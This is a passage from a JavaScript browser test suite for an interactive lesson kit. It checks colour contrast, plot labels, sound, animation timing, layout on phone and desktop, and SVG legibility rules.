  const hex = (h) => [1, 3, 5].map((i) => parseInt(h.slice(i, i + 2), 16));
  const lum = (p) => { const v = p.map((x) => { x /= 255; return x <= 0.03928 ? x / 12.92 : Math.pow((x + 0.055) / 1.055, 2.4); }); return 0.2126 * v[0] + 0.7152 * v[1] + 0.0722 * v[2]; };
  const con = (a, b) => { const x = lum(hex(a)), y = lum(hex(b)); return (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05); };
  const palettes = { light: kitJs.match(/var LIGHT = \{([\s\S]*?)\};/)[1], dark: kitJs.match(/var DARK = \{([\s\S]*?)\};/)[1] };
  const weak = [];
  for (const [name, src] of Object.entries(palettes)) {
    const P = Object.fromEntries([...src.matchAll(/(\w+): '(#[0-9A-Fa-f]{6})'/g)].map((m) => [m[1], m[2]]));
    for (const k of ['ink', 'muted', 'accent', 'accent2', 'warn', 'good', 'amberLine', 'cat1', 'cat2', 'cat3', 'cat4']) {
      const c = Math.min(con(P[k], P.bg), con(P[k], P.panel));
      if (c < 3) weak.push(name + ' ' + k + ' ' + c.toFixed(2));
    }
  }
  expect('every line and text role is at least 3:1 against the page and the panel, light and dark', !weak.length, weak);

  // Plots: shading between lines, labels clear of lines.
  const plotBody = '<div id="pl"></div><div class="k-controls" id="c"></div><script>\n' +
    "K.control({ id: 'k', label: 'k', min: 0.2, max: 1, step: 0.1, value: 0.5, into: '#c' });\n" +
    "const pl = K.plot('#pl', { x: { min: 0, max: 10, label: 'x' }, y: { min: 0, max: 10, label: 'y' } });\n" +
    "K.update((p) => pl.draw({ series: [{ fn: (x) => x, label: 'upper' }, { fn: (x) => p.k * x, label: 'lower' }], shade: [{ between: ['upper', 'lower'], label: 'the gap' }, { between: ['lower', 0], x0: 0, x1: 2, color: 'fill1' }],\n" +
    "  marks: [{ x: 5, y: 5, label: 'five, five' }], lines: [{ x: 9.6, label: 'near the edge' }] }));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  fr = await live(plotBody);
  const pinfo = await fr.evaluate(() => {
    const api = K.$('#pl').__kplot, cv = api.canvas, c2 = cv.getContext('2d'), dpr = cv.width / cv.clientWidth;
    const px = (x, y) => [...c2.getImageData(Math.round(api.x(x) * dpr), Math.round(api.y(y) * dpr), 1, 1).data];
    const onLine = (l) => { for (let x = 0; x <= 10; x += 0.05) { const X = api.x(x), Y = api.y(x); if (X > l.x && X < l.x + l.w && Y > l.y && Y < l.y + l.h) return true; } return false; };
    const labels = api.labels;
    return { gap: px(8, 6), outside: px(2, 9), labels, markOnLine: labels.filter((l) => l.text === 'five, five').map(onLine)[0],
      lineLabel: labels.find((l) => l.text === 'near the edge'), lineX: api.x(9.6), box: api.box, gapLabel: labels.find((l) => l.text === 'the gap') };
  });
  const tinted = (c) => c[3] > 40 && !(c[0] > 245 && c[1] > 245 && c[2] > 245);
  expect('shade fills the gap between two series (and not outside it)', tinted(pinfo.gap) && !tinted(pinfo.outside), pinfo);
  expect('the shade label is drawn', !!pinfo.gapLabel, pinfo.labels);
  expect('a mark label sits clear of the line through its dot', pinfo.markOnLine === false, pinfo.labels);
  expect('a reference line label sits beside its line (not across it), inside the plot',
    pinfo.lineLabel && (pinfo.lineLabel.x + pinfo.lineLabel.w <= pinfo.lineX || pinfo.lineLabel.x >= pinfo.lineX) && pinfo.lineLabel.x >= pinfo.box.x, pinfo);

  // K.labels nudges a label off a fixed one.
  fr = await live('<svg id="sv" viewBox="0 0 200 60" width="100%"><text x="100" y="30" text-anchor="middle" font-size="12">fixed label</text><g id="lg"></g></svg><div class="k-controls" id="c"></div><script>\n' +
    "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.5, value: 0.5, into: '#c' });\nK.update(() => K.labels('#lg', [{ x: 100, y: 30, text: 'moving label' }, { x: 199, y: 12, text: 'edge label' }]));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>");
  const lb = await fr.evaluate(() => { const t = [...document.querySelectorAll('text')].map((e) => e.getBoundingClientRect()); const s = K.$('#sv').getBoundingClientRect();
    const ov = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom; return { overlap: ov(t[0], t[1]), inside: t.every((r) => r.left >= s.left - 1 && r.right <= s.right + 1) }; });
  const lbRep = await host(() => window.m.selftest());
  expect('K.labels moves a label off another and keeps labels inside the drawing', !lb.overlap && lb.inside && lbRep.ok, { lb, clipped: lbRep.clipped });

  // Sound in the real frame: plays after a press, never before.
  fr = await live(body(plain + "\nK.sound.tone(440);\nK.button({ label: 'Hear it', into: '#c', press: () => K.sound.chord([261.63, 329.63, 392], { dur: 0.5 }) });"));
  const before = await fr.evaluate(() => ({ playing: K.sound.playing }));
  await fr.click('button.k-btn');
  await app.page.waitForTimeout(120);
  const after = await fr.evaluate(() => ({ playing: K.sound.playing, muted: K.sound.muted, ready: K.sound.ready }));
  const sw = await host(() => window.m.selftest());
  expect('K.sound stays silent on load (with advice) and plays after a press, under the CSP', !before.playing && after.playing && after.ready && !after.muted && sw.warnings.some((w) => /before Dan pressed anything/.test(w)), { before, after, w: sw.warnings });
  await fr.evaluate(() => K.sound.stop());

  // An animation Dan plays keeps the app told he is busy (its study minutes): Play and Pause post
  // a change at once, and a playing one posts at least every 2 s, also while it drives a slider
  // (each set() used to restart the 250 ms wait, so nothing came until it stopped). One that
  // plays by itself, with Dan never touching the page, posts nothing.
  const animBody = (auto) => '<div class="k-controls" id="c"></div><p id="say"></p><script>\n' +
    "const pos = K.control({ id: 'x', label: 'Position', min: 0, max: 100, step: 1, value: 0, into: '#c' });\nlet exact = null;\n" +
    "K.anim({ label: 'Play', into: '#c'" + (auto ? ', autoplay: true' : '') + ", step: (dt) => { const from = exact !== null && Math.abs(exact - pos.get()) < 1 ? exact : pos.get(); exact = (from + dt * 5) % 100; pos.set(exact); } });\n" +
    "K.update((p) => { K.$('#say').textContent = 'At ' + p.x + ' along.'; });\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  const watch = async (html) => {
    await host(async (h) => {
      if (window.m) window.m.destroy();
      window.__ch = [];
      const box = document.body.appendChild(document.createElement('div'));
      window.m = U.sandbox.mount(box, { html: h, onChange: (st) => window.__ch.push(st.params.x) });
      await window.m.ready;
    }, html);
    return app.page.frames().filter((f) => f !== app.page.mainFrame() && !f.isDetached() && f.url() === 'about:srcdoc').pop();
  };
  fr = await watch(animBody(false));
  const count = () => host(() => window.__ch.length);
  await fr.click('.k-anim button');
  await app.page.waitForTimeout(600);
  const atPlay = await count();
  await app.page.waitForTimeout(4400);
  const whilePlaying = await count();
  await fr.click('.k-anim button');
  await app.page.waitForTimeout(400);
  const atPause = await count();
  expect('Play posts a change at once, a playing animation driving a slider posts one at least every 2 s, and Pause posts one',
    atPlay >= 1 && whilePlaying - atPlay >= 2 && atPause > whilePlaying, { atPlay, whilePlaying, atPause, xs: await host(() => window.__ch) });
  fr = await watch(animBody(true));
  await app.page.waitForTimeout(4500);
  const auto = { n: await count(), x: await host(() => window.m.get().then((st) => st.params.x)) };
  expect('an animation playing by itself (Dan has not touched the page) posts no change', auto.n === 0 && auto.x > 0, auto);
  await host(() => { window.m.destroy(); window.m = null; });

  // Figures are capped on desktop and centred, and fill the phone.
  const figBody = '<svg id="fig" viewBox="0 0 340 200" width="100%" role="img" aria-label="f"><rect width="340" height="200" fill="var(--k-panel)"/><text x="10" y="20" font-size="12">label</text></svg>' +
    '<p>Icon <svg id="icon" viewBox="0 0 16 16" width="16" height="16"><circle cx="8" cy="8" r="6"/></svg> inline</p>' + body(plain);
  fr = await live(figBody);
  const phone = await fr.evaluate(() => ({ w: K.$('#fig').getBoundingClientRect().width, col: document.body.clientWidth - 32, fig: K.$('#fig').classList.contains('k-fig'), icon: K.$('#icon').classList.contains('k-fig') }));
  expect('at phone width a figure fills the column', phone.fig && !phone.icon && Math.abs(phone.w - phone.col) <= 2, phone);
  // A canvas K.stage shrinks to fit a phone keeps its shape: a circle stays round (audit 3, #21).
  fr = await live('<canvas id="cv" width="680" height="800"></canvas><div class="k-controls" id="c"></div><script>\n' +
    ['a', 'b', 'c'].map((id) => "K.control({ id: '" + id + "', label: 'Setting " + id + "', min: 0, max: 1, step: 0.1, value: 0.5, into: '#c' });").join('\n') +
    "\nK.stage('#cv', '#c');\nconst cx = K.$('#cv').getContext('2d'); cx.beginPath(); cx.arc(340, 400, 300, 0, 7); cx.fill();\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>");
  const cvs = await fr.evaluate(() => { const r = K.$('#cv').getBoundingClientRect(), st = document.querySelector('.k-stage').getBoundingClientRect(); return { w: r.width, h: r.height, stage: st.height, page: document.documentElement.clientWidth }; });
  expect('a 680 x 800 canvas in a K.stage on a phone is capped in height and keeps its 0.85 shape', cvs.page < 560 && cvs.stage <= 602 && Math.abs(cvs.w / cvs.h - 0.85) < 0.01, cvs);
  await app.close();

  const wide = await openApp({ width: 1280, height: 900, file: PAGE });
  await wide.page.goto(wide.url('#/'));
  await wide.page.evaluate(async (html) => {
    await U.rt.ready;
    const box = document.body.appendChild(document.createElement('div'));
    box.style.cssText = 'max-width:720px;margin:16px auto;padding:0 16px';
    window.m = U.sandbox.mount(box, { html });
    await window.m.ready;
    await new Promise((r) => setTimeout(r, 300));
  }, figBody);
  const wf = wide.page.frames().find((f) => f !== wide.page.mainFrame());
  const desk = await wf.evaluate(() => { const r = K.$('#fig').getBoundingClientRect(); return { w: r.width, left: r.left, right: document.documentElement.clientWidth - r.right, page: document.documentElement.clientWidth }; });
  expect('on desktop a 340-wide figure is capped near 1.45x (493 px) and centred', Math.abs(desk.w - 493) <= 2 && Math.abs(desk.left - desk.right) <= 2, desk);

  // K.stage on a laptop: a visual centred with a max-width and auto margins fills the stage's
  // left column (up to that max-width), so a grid of tiles in it is not squeezed to one column.
  // The july-1914 exemplar shows its seven tiles four to a row in the lesson's laptop frames.
  const tileBody = body(plain + "\nK.stage('#scene', '#c');", { html: '<div id="scene" style="max-width:560px;margin-left:auto;margin-right:auto">' +
    '<div id="tiles" style="display:grid;grid-template-columns:repeat(auto-fill,minmax(6rem,1fr));gap:8px">' +
    ['Serbia', 'Germany', 'Russia', 'France', 'Belgium', 'Britain'].map((t) => '<b class="panel">' + t + '</b>').join('') + '</div></div>' });
  const july = examples.find((e) => e.name === 'july-1914').body;
  // The same with no max-width: the visual is itself the grid of tiles, centred with auto margins.
  const gridBody = body(plain + "\nK.stage('#scene', '#c');", { html: '<div id="scene" style="display:grid;grid-template-columns:repeat(auto-fill,minmax(6rem,1fr));gap:8px;margin:0 auto">' +
    ['Serbia', 'Germany', 'Russia', 'France', 'Belgium', 'Britain'].map((t) => '<b class="panel">' + t + '</b>').join('') + '</div>' });
  const mountStage = async (html, width) => {
    await wide.page.evaluate(async ([h, w]) => {
      if (window.st) window.st.destroy();
      const box = document.getElementById('stagebox') || document.body.appendChild(Object.assign(document.createElement('div'), { id: 'stagebox' }));
      box.style.cssText = 'width:' + w + 'px';
      window.st = U.sandbox.mount(box, { html: h });
      await window.st.ready;
      await new Promise((r) => setTimeout(r, 300));
    }, [html, width]);
    return wide.page.frames().filter((f) => f !== wide.page.mainFrame() && !f.isDetached()).pop();
  };
  for (const [name, html, tiles] of [['a centred tile grid', tileBody, '#tiles > *'], ['july-1914', july, '.nation'], ['a grid of tiles centred with auto margins', gridBody, '#scene > *']]) {
    for (const w of [926, 1086]) {
      const sf = await mountStage(html, w);
      const s = await sf.evaluate((sel) => {
        const st = document.querySelector('.k-stage'), v = st.firstElementChild, c = st.lastElementChild;
        const col = parseFloat(getComputedStyle(st).gridTemplateColumns), max = parseFloat(getComputedStyle(v).maxWidth) || Infinity;
        const lefts = [...document.querySelectorAll(sel)].map((t) => Math.round(t.getBoundingClientRect().left));
        return { col: Math.round(col), visual: Math.round(v.getBoundingClientRect().width), max, beside: c.getBoundingClientRect().left > v.getBoundingClientRect().right, cols: new Set(lefts).size, tiles: lefts.length };
      }, tiles);
      expect(`${name} in a ${w} px K.stage: the visual fills its column (up to its max-width) beside the controls, tiles ${name === 'july-1914' ? 'four' : 'several'} to a row`,
        s.beside && Math.abs(s.visual - Math.min(s.col, s.max)) <= 2 && (name === 'july-1914' ? s.cols === 4 : s.cols >= 4), s);
    }
  }
  // ...but a fixed-size drawing the body centres (auto margins on its wrapper, text-align, or
  // justify-self) stays centred in the column at its own size, not stretched to the left edge.
  const dial = '<canvas id="cv" width="260" height="260" style="width:260px;height:260px"></canvas>';
  for (const [name, html] of [
    ['a wrapper with auto margins', '<div id="scene" style="margin:0 auto">' + dial + '<p class="caption">The dial</p></div>'],
    ['a wrapper with auto margins and text-align: center', '<div id="scene" style="margin:0 auto;text-align:center">' + dial + '</div>'],
    ['a wrapper with justify-self: center', '<div id="scene" style="justify-self:center">' + dial + '</div>'],
  ]) {
    const sf = await mountStage(body(plain + "\nK.stage('#scene', '#c');", { html }), 926);
    const s = await sf.evaluate(() => {
      const st = document.querySelector('.k-stage'), sr = st.getBoundingClientRect(), d = document.getElementById('cv').getBoundingClientRect();
      const col = parseFloat(getComputedStyle(st).gridTemplateColumns);
      return { col: Math.round(col), drawing: Math.round(d.width), centre: Math.round(d.left + d.width / 2 - sr.left), want: Math.round(col / 2), beside: st.lastElementChild.getBoundingClientRect().left > d.right };
    });
    expect(`a 260 px drawing centred by ${name} in a 926 px K.stage stays centred in its column at its own size`,
      s.beside && s.drawing === 260 && Math.abs(s.centre - s.want) <= 2, s);
  }
  await wide.page.evaluate(() => { window.st.destroy(); document.getElementById('stagebox').remove(); });

  // reach(): can the lesson's target be met by moving its control?
  const brayton = examples.find((e) => e.kind === 'quantity').body;
  const sorter = examples.find((e) => e.kind === 'concept').body;
  const reach = await wide.page.evaluate(async ([b, srt]) => ({
    yes: await U.sandbox.reach(b, { control: 'r', output: 'eff', target: 60, tolerance: 1.5 }),
    no: await U.sandbox.reach(b, { control: 'r', output: 'eff', target: 80, tolerance: 1 }),
    choice: await U.sandbox.reach(srt, { control: 'by', output: 'alike', target: 100, tolerance: 0 }),
    missing: await U.sandbox.reach(b, { control: 'nope', output: 'eff', target: 1, tolerance: 1 }),
    mounted: await U.sandbox.reach(window.m, { control: 'a', output: 'y', target: 1.4, tolerance: 0.01 }),
  }), [brayton, sorter]);
  expect('reach(): a reachable target reports the setting that meets it', reach.yes.reachable && reach.yes.best.value === 25 && near(reach.yes.best.output, 60.1, 0.1) && reach.yes.tried === 50, reach.yes);
  expect('reach(): an unreachable target says so, with the closest it gets', !reach.no.reachable && reach.no.best.value === 50 && near(reach.no.best.output, 67.3, 0.05), reach.no);
  expect('reach(): a choice is tried through every option', reach.choice.reachable && reach.choice.best.value === 'column' && reach.choice.tried === 3, reach.choice);
  expect('reach(): a missing control is not reachable, with a reason', !reach.missing.reachable && /No control "nope"/.test(reach.missing.error || ''), reach.missing);
  expect('reach(): works on a mounted frame too', reach.mounted.reachable && reach.mounted.best.value === 0.7, reach.mounted);
  expect('no page errors in the live-frame tests', !wide.errors.length, wide.errors);
  await wide.close();
}

// ---------- eval run 2: what Dan can read, timing, one control per action (panel 7, 12, 17, 18) ----------
section('legibility, colour, timing and actions (eval run 2)');
{
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  const test = (html, o) => app.page.evaluate(([h, opts]) => U.sandbox.test(h, opts), [html, o || {}]);
  const has = (list, re) => (list || []).some((m) => re.test(m));
  const all = (r) => [].concat(r.errors || [], r.clipped || [], (r.sweep && r.sweep.problems) || []);
  // A drawing about 340 units wide (as KIT.md asks) with one control.
  const draw = (svg, js = '', o = {}) => '<svg id="d" viewBox="0 0 ' + (o.w || 340) + ' ' + (o.h || 200) + '" width="100%" role="img" aria-label="drawing">' + svg + '</svg>' +
    '<div class="k-controls" id="c"></div><script>\n' + "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.5, value: 0.5, into: '#c' });\n" + js +
    "\nK.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  const phone = { widths: [340] };

  // Text size on a phone (7 c): under 11 CSS px in the 340 px frame fails, saying what to use.
  let r = await test(draw('<text x="20" y="40" font-size="10">tiny label</text>'), phone);
  expect('SVG text 10 units high in a 340-wide drawing fails on a phone (about 9 px), naming the size to use',
    !r.ok && has(r.clipped, /SVG text "tiny label" shows at 9\.\d px on a phone, too small to read: give it a font-size of at least 13/), r.clipped);
  r = await test(draw('<text x="20" y="40" font-size="14">a label</text>', '', { w: 600 }), phone);
  expect('...and so does 14-unit text in a 600-wide drawing (shown at half size)', !r.ok && has(r.clipped, /SVG text "a label" shows at 7\.\d px on a phone/), r.clipped);
  r = await test(draw('<text x="20" y="40" font-size="10">tiny label</text>'), { widths: [720] });
  expect('...but the phone rule is for the phone: at 720 px the same drawing is bigger and passes', r.ok, all(r));
  r = await test(draw('<text x="20" y="40" font-size="13">label</text><text x="20" y="70" font-size="12">smallest allowed</text>'), phone);
  expect('13-unit and 12-unit text in a 340-wide drawing pass on a phone', r.ok, all(r));

  // Lines and arrowheads through labels (7 c), and the lines that are fine.
  const flat = '<line x1="0" y1="100" x2="340" y2="100" stroke="var(--k-accent2)" stroke-width="2"/>';
  r = await test(draw(flat + '<text x="170" y="105" text-anchor="middle" font-size="14">40°</text>'), phone);
  expect('a line through a label fails, naming the line', !r.ok && has(r.clipped, /SVG text "40°" has a line through it \(<line>\): move the label off the line \(K\.labels with avoid/), r.clipped);
  r = await test(draw('<path d="M10 150 C 100 20, 240 20, 330 150" fill="none" stroke="var(--k-accent)" stroke-width="2.5" stroke-dasharray="6 4"/><text x="170" y="57" text-anchor="middle" font-size="14">the beam</text>'), phone);
  expect('...a dashed curve through one too', !r.ok && has(r.clipped, /SVG text "the beam" has a line through it \(<path>\)/), r.clipped);
  r = await test(draw(flat + '<text x="170" y="92" text-anchor="middle" font-size="14">40°</text><text x="170" y="117" text-anchor="middle" font-size="14">below it</text>'), phone);
  expect('labels just above and just below a line pass', r.ok, all(r));
  r = await test(draw('<line x1="0" y1="100" x2="340" y2="100" stroke="var(--k-line)" stroke-width="1"/><text x="170" y="105" text-anchor="middle" font-size="14">over a gridline</text>'), phone);
  expect('a faint gridline (--k-line) behind a label passes: its halo keeps it readable', r.ok, all(r));
  r = await test(draw(flat + '<rect x="140" y="88" width="60" height="22" rx="6" fill="var(--k-bg)"/><text x="170" y="104" text-anchor="middle" font-size="14">40°</text>'), phone);
  expect('a label on its own backing pill, painted over the line, passes', r.ok, all(r));
  r = await test(draw('<path d="M60 160 M200 40 L300 40" fill="none" stroke="var(--k-ink)" stroke-width="2"/><text x="120" y="104" font-size="14">between</text>'), phone);
  expect('two parts of one path (M … M …) are never joined into a line through what lies between', r.ok, all(r));
  const head = '<defs><marker id="ah" viewBox="0 0 10 10" refX="0" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0L10 5L0 10z" fill="var(--k-ink)"/></marker></defs>' +
    '<line x1="200" y1="180" x2="200" y2="130" stroke="var(--k-ink)" stroke-width="2" marker-end="url(#ah)"/>';
  r = await test(draw(head + '<text x="200" y="124" text-anchor="middle" font-size="14">runs out first</text>'), phone);
  expect('a label sitting on an arrowhead (marker-end) fails', !r.ok && has(r.clipped, /SVG text "runs out first" sits on an arrowhead \(<line>\)/), r.clipped);
  r = await test(draw(head + '<text x="200" y="104" text-anchor="middle" font-size="14">runs out first</text>'), phone);
  expect('...the same label clear of the tip passes', r.ok, all(r));

  // Contrast (7 c): 3:1 against what is behind the text, in both themes.
  r = await test(draw('<text x="20" y="40" font-size="14" fill="var(--k-fill2)">pale words</text>'), phone);
  expect('text in a fill colour on the page fails for contrast', !r.ok && has(r.clipped, /SVG text "pale words" is hard to read: 1\.\d:1 contrast with the page \(it needs 3:1\)/), r.clipped);
  r = await test(draw('<text x="20" y="40" font-size="14" fill="var(--k-ink)" opacity="0.3">faded words</text>'), phone);
  expect('...and so does ink faded to 30%', !r.ok && has(r.clipped, /SVG text "faded words" is hard to read/), r.clipped);
  r = await test(draw('<rect x="10" y="20" width="200" height="40" rx="8" fill="var(--k-accent2)"/><text x="20" y="46" font-size="14" fill="var(--k-on-accent2)">on the navy box</text>' +
    '<rect x="10" y="80" width="200" height="40" fill="var(--k-fill2)"/><text x="20" y="106" font-size="14">ink on amber</text>' +
    '<text x="20" y="150" font-size="14" fill="var(--k-cat2)">orange series</text><text x="200" y="150" font-size="14" fill="var(--k-cat4)">aqua series</text>'), { widths: [340, 720] });
  expect('text on a box is measured against the box (on-accent2 on navy, ink on amber), and cat2 / cat4 labels pass', r.ok, all(r));
  const fixed = (when) => draw('<text id="t" x="20" y="40" font-size="14">navy label</text>', when === 'load'
    ? "const NAVY = K.color('accent2'); K.$('#t').setAttribute('fill', NAVY);"
    : "K.update(() => K.$('#t').setAttribute('fill', K.color('accent2')));");
  r = await test(fixed('load'), phone);
  expect('a colour fixed once at load fails in the other theme (navy on the dark page)', !r.ok && has(r.clipped, /SVG text "navy label" is hard to read: 1\.\d:1 contrast with the page .*\(at the opening state, in the dark theme\)/), r.clipped);
  r = await test(fixed('update'), phone);
  expect('...the same colour set in K.update follows the theme and passes', r.ok, all(r));

  // Labels that run together on one row (7 c): advice, not a failure.
  const width = await app.page.evaluate(() => { const c = document.createElement('canvas').getContext('2d'); c.font = '14px system-ui, -apple-system, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif'; return c.measureText('grabs it').width; });
  const rowAt = (gap) => draw('<text x="20" y="60" font-size="14">grabs it</text><text x="' + (20 + width + gap).toFixed(1) + '" y="60" font-size="14">lets it go</text>');
  r = await test(rowAt(1.5), phone);
  expect('two labels a pixel or two apart on one row get advice (they read as one), without failing', r.ok && has(r.warnings, /SVG labels "grabs it" and "lets it go" are (only \d px apart|touching) on one row/), r);
  r = await test(rowAt(14), phone);
  expect('...and none when they have room', r.ok && !has(r.warnings, /on one row/), r.warnings);

  // Fills and strokes the theme can't follow or the browser can't paint (7 c): errors.
  r = await test(draw('<rect x="10" y="10" width="40" height="40" fill="white"/><line x1="0" y1="80" x2="100" y2="80" stroke="var(--k-navy)"/>' +
    '<rect x="60" y="10" width="40" height="40" fill="url(#nothing)"/><circle cx="150" cy="30" r="10" fill="#12"/>'), phone);
  expect('a colour name, an unknown var(--k-…), a url(#…) to nothing and a typo all fail',
    !r.ok && has(r.sweep.problems, /an SVG <rect> has fill "white": it is a colour name, which does not follow the theme/) && has(r.sweep.problems, /has stroke "var\(--k-navy\)": it uses --k-navy, which is not a kit colour/) &&
    has(r.sweep.problems, /fill "url\(#nothing\)": it points to #nothing, which is not on the page/) && has(r.sweep.problems, /fill "#12": it is not a colour/), r.sweep);
  r = await test(draw('<defs><linearGradient id="gr"><stop offset="0" stop-color="var(--k-fill1)"/></linearGradient></defs><rect x="10" y="10" width="40" height="40" fill="var(--k-fill1)" stroke="currentColor"/>' +
    '<rect x="60" y="10" width="40" height="40" fill="url(#gr)"/><circle id="dot" cx="150" cy="30" r="10" fill="none" stroke="transparent"/>', "K.update(() => { K.$('#dot').style.fill = K.color('cat1', 0.5); });"), phone);
  expect('roles, currentColor, none, transparent, a real gradient and K.color values pass', r.ok, all(r));
  // Skeptic round 2: color-mix() over the kit's colours, initial and unset are colours (read through
  // computed style); a color-mix() of a variable the kit lacks is not.
  r = await test(draw('<rect x="10" y="10" width="40" height="40" fill="color-mix(in srgb, var(--k-accent2) 40%, transparent)"/>' +
    '<rect x="60" y="10" width="40" height="40" fill="initial" stroke="unset"/><circle cx="150" cy="30" r="10" style="fill: color-mix(in srgb, var(--k-warn), var(--k-bg))"/>'), phone);
  expect('color-mix() over kit colours, initial and unset pass as colours', r.ok, all(r));
  r = await test(draw('<rect x="10" y="10" width="40" height="40" fill="color-mix(in srgb, var(--k-nope) 40%, transparent)"/>'), phone);
  expect('...a color-mix() of a variable the kit does not define still fails', !r.ok && has(r.sweep.problems, /fill "color-mix\(in srgb, var\(--k-nope\) 40%, t…": it is not a colour/), r.sweep);
  // A label with its own halo in the colour behind it (paint-order: stroke) over a line passes; a
  // coloured outline does not; a tiny dot under a label is no backing pill.
  r = await test(draw(flat + '<text x="170" y="105" text-anchor="middle" font-size="14" stroke="var(--k-bg)" stroke-width="4" paint-order="stroke" stroke-linejoin="round">40°</text>'), phone);
  expect('a label with its own page-coloured halo (paint-order: stroke) over a line passes', r.ok, all(r));
  r = await test(draw(flat + '<text x="170" y="105" text-anchor="middle" font-size="14" stroke="var(--k-accent)" stroke-width="4" paint-order="stroke">40°</text>'), phone);
  expect('...a coloured outline is no halo: the line through it still fails', !r.ok && has(r.clipped, /SVG text "40°" has a line through it/), r.clipped);
  r = await test(draw(flat + '<circle cx="170" cy="100" r="3" fill="var(--k-accent2)"/><text x="170" y="105" text-anchor="middle" font-size="14">a label</text>'), phone);
  expect('a small dot under a label is not its backing pill: the line through the label still fails', !r.ok && has(r.clipped, /SVG text "a label" has a line through it \(<line>\)/), r.clipped);
  // K.labels with more labels than room (a five-event timeline with every stem in avoid): one
  // fault for the drawing with a fix the body can make, never "use K.labels with avoid" again.
  r = await test(draw('<g id="stems"></g><line x1="10" y1="150" x2="330" y2="150" stroke="var(--k-strong)" stroke-width="2"/><g id="ev"></g>',
    "const E = [[1897, 'NUWSS founded'], [1903, 'WSPU forms'], [1913, 'Cat and Mouse Act'], [1918, 'Some women vote'], [1928, 'Equal franchise']];\n" +
    "K.update(() => { const g = K.$('#stems'); g.textContent = ''; const x = (y) => 20 + (y - 1895) * 300 / 35;\n" +
    "  E.forEach((e) => g.appendChild(K.svg('line', { x1: x(e[0]), y1: 150, x2: x(e[0]), y2: 40, stroke: 'var(--k-accent2)', 'stroke-width': 2 })));\n" +
    "  K.labels('#ev', E.map((e, i) => ({ x: x(e[0]), y: 60 + (i % 2) * 40, text: e[0] + ' ' + e[1] })), { avoid: '#stems line' }); });", { h: 170 }), phone);
  expect('K.labels that cannot honour avoid: one fault for the drawing (fewer labels, a key, or a list beside it), no per-label "K.labels with avoid" advice',
    !r.ok && r.clipped.filter((m) => /^K\.labels has more labels than room in <svg#d[.\w-]*>: .*Label fewer things .*a key under the drawing, or a list beside it/.test(m)).length === 1 &&
    !has(r.clipped, /K\.labels with avoid/), r.clipped);

  // Animations play 3 s of their own time (12): a fault after 2.4 s is caught.
  r = await test(body(plain + "\nlet tt = 0; const sp = K.readout({ id: 'speed', label: 'Speed', into: '#o' });\nK.anim({ label: 'Go', into: '#c', step: (dt) => { tt += dt; sp.set(tt > 2.4 ? NaN : tt); } });"), phone);
  expect('the self-test plays each K.anim for 3 s: NaN after 2.4 s is caught', !r.ok && has(r.sweep.problems, /readout "speed" was given NaN \(at playing "Go"/), r.sweep);

  // One control per action (17): a switch, a button or the motion itself already starting what a Play button plays.
  const dup = (how, button) => '<div class="k-controls" id="c"></div><script>\n' +
    "const on = K.toggle({ id: 'on', label: 'Speaker on', into: '#c' });\n" +
    "const run = K.anim({ label: 'Run', into: '#c'" + (button ? '' : ', button: false') + ", step: () => { " + (how === 'flip' ? "on.set(true);" : '') + " } });\n" +
    (how === 'switch' ? "K.update((p) => { if (p.on) run.play(); else run.pause(); });\n" : '') +
    (how === 'button' ? "K.button({ label: 'Send it', into: '#c', press: () => run.play() });\n" : '') +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  r = await test(dup('switch', true), phone);
  expect('a switch that starts a motion with its own Play button gets advice to use button: false', r.ok && has(r.warnings, /The switch "on" already starts the motion that "Run" plays: use K\.anim\(\{button: false\}\)/), r.warnings);
  r = await test(dup('button', true), phone);
  expect('...so does a button that starts it', has(r.warnings, /The button "Send it" already starts the motion that "Run" plays/), r.warnings);
  r = await test(dup('flip', true), phone);
  expect('...and a Play button whose motion flips the switch', has(r.warnings, /Playing "Run" flips the switch "on": the switch already starts this motion/), r.warnings);
  r = await test(dup('switch', false), phone);
  expect('...but none with button: false (one control per action)', r.ok && !has(r.warnings, /already starts|flips the switch/), r.warnings);

  // K.drag in the self-test: its toValue is asked about the drawing's corners.
  const knob = (js) => draw('<circle id="knob" cx="170" cy="100" r="10" fill="var(--k-accent2)"/>', js);
  r = await test(knob("K.drag('#knob', { control: 'a', toValue: (x) => (x - 170) / 0 * 0 });"), phone);
  expect('a K.drag whose toValue gives NaN fails, saying where', !r.ok && has(r.sweep.problems, /K\.drag on <circle#knob>: toValue\(170, 100\) gave NaN, so a drag there does nothing/), r.sweep);
  r = await test(knob("K.drag('#knob', { control: 'zz', toValue: (x) => x / 340 });"), phone);
  expect('...one naming a control that does not exist fails', !r.ok && has(r.sweep.problems, /K\.drag on <circle#knob> moves control "zz", which does not exist/), r.sweep);
  r = await test(knob("K.drag('#knob', { control: 'a', toValue: (x) => x / 340 });\nK.update((p) => K.$('#knob').setAttribute('cx', 20 + p.a * 300));"), phone);
  expect('...and a good one passes (its 44 px target adds nothing the test minds)', r.ok, all(r));
  r = await test(knob("K.update((p) => { K.$('#d').innerHTML = '<circle id=\"knob\" cx=\"' + (20 + p.a * 300) + '\" cy=\"100\" r=\"10\" fill=\"var(--k-accent2)\"/>'; });\nK.drag('#knob', { control: 'a', toValue: (x) => x / 340 });"), phone);
  expect('a K.drag whose element K.update redraws (the binding is lost) gets a warning with the fix',
    has(r.warnings, /K\.drag on <circle#knob> left the page when the drawing was redrawn, so dragging does nothing now: create the dragged element once, outside K\.update/), r.warnings);

  // A word readout tile never splits its longest word, even one shown only later (at XL on a phone).
  r = await test('<div class="k-controls" id="c"></div><div class="k-readouts" id="o"></div><script>\n' +
